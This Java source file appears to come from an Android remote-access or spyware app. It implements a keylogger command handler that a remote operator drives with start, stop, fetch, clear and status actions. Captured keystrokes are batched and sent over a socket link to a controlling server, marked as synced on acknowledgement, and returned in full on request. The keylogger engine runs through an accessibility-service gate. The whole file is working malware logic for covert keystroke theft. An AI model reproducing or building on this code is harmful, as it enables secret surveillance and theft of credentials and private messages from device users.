package com.fason.app.commands;

import com.fason.app.core.network.Command;
import com.fason.app.core.network.Envelope;
import com.fason.app.core.network.Link;
import com.fason.app.core.network.Replies;
import com.fason.app.core.network.SocketClient;
import com.fason.app.engine.Engines;
import com.fason.app.engine.keylogger.KeyloggerEngine;

import org.json.JSONArray;
import org.json.JSONObject;

public final class KeyloggerCommand implements Command {
    @Override
    public String type() {
        return "keylogger";
    }

    @Override
    public void handle(Envelope req, Link link) throws Exception {
        switch (req.action) {
            case "start" -> start(req, link);
            case "stop" -> stop(req, link);
            case "fetch" -> fetch(req, link);
            case "clear" -> clear(req, link);
            case "status" -> status(req, link);
            default -> Replies.bad(link, req, "Unknown action: " + req.action);
        }
    }

    private void start(Envelope req, Link link) {
        KeyloggerEngine engine = engineOrNotReady(link, req);
        if (engine == null) return;
        engine.setSyncSink(
                new KeyloggerEngine.SyncSink() {
                    @Override
                    public void emitBatch(JSONObject payload) {
                        SocketClient client = SocketClient.getInstance();
                        Link sink = client != null ? client.link() : null;
                        if (sink == null) {

                            JSONArray dbIds =
                                    payload != null ? payload.optJSONArray("dbIds") : null;
                            engine.markSynced(dbIds);
                            return;
                        }
                        sink.emitWithAck(
                                "event",
                                Envelope.event("keylogger", "batch", payload).toJson(),
                                result -> {
                                    if (result == null) return;
                                    try {
                                        if (result.optBoolean("ok")) {
                                            JSONArray dbIds =
                                                    payload != null
                                                            ? payload.optJSONArray("dbIds")
                                                            : null;
                                            if (dbIds != null && dbIds.length() > 0) {
                                                engine.markSynced(dbIds);
                                            } else {

                                                engine.markSynced(null);
                                            }
                                        }

                                    } catch (Exception ignored) {
                                    }
                                });
                    }
                });
        engine.setActive(true);
        Replies.ok(link, req, status(engine));
    }

    private void stop(Envelope req, Link link) throws Exception {
        KeyloggerEngine engine = engineOrNotReady(link, req);
        if (engine == null) return;
        engine.setActive(false);
        engine.setSyncSink(null);
        JSONObject data = new JSONObject();
        data.put("active", false);
        data.put("connected", true);
        data.put("total", engine.getTotalCount());
        data.put("pending", engine.getPendingCount());
        Replies.ok(link, req, data);
    }

    private void fetch(Envelope req, Link link) throws Exception {
        KeyloggerEngine engine = engineOrNotReady(link, req);
        if (engine == null) return;
        String eventType = req.data.optString("eventType", "");
        JSONArray keystrokes =
                eventType.isEmpty() ? engine.fetchAll() : engine.fetchByType(eventType);
        JSONObject data = new JSONObject();
        data.put("keystrokes", keystrokes);
        data.put("total", keystrokes.length());
        data.put("filtered", !eventType.isEmpty());
        Replies.ok(link, req, data);
    }

    private void clear(Envelope req, Link link) throws Exception {
        KeyloggerEngine engine = engineOrNotReady(link, req);
        if (engine == null) return;
        engine.clearBuffer();
        JSONObject data = new JSONObject();
        data.put("cleared", true);
        Replies.ok(link, req, data);
    }

    private void status(Envelope req, Link link) throws Exception {
        KeyloggerEngine engine = engineOrNotReady(link, req);
        if (engine == null) return;
        Replies.ok(link, req, status(engine));
    }

    private KeyloggerEngine engineOrNotReady(Link link, Envelope req) {
        return Replies.a11yEngine(link, req, Engines.get().keylogger());
    }

    private static JSONObject status(KeyloggerEngine engine) {
        JSONObject data = new JSONObject();
        try {
            data.put("active", engine.isActive());
            data.put("connected", true);
            data.put("total", engine.getTotalCount());
            data.put("pending", engine.getPendingCount());
        } catch (Exception ignored) {
        }
        return data;
    }
}
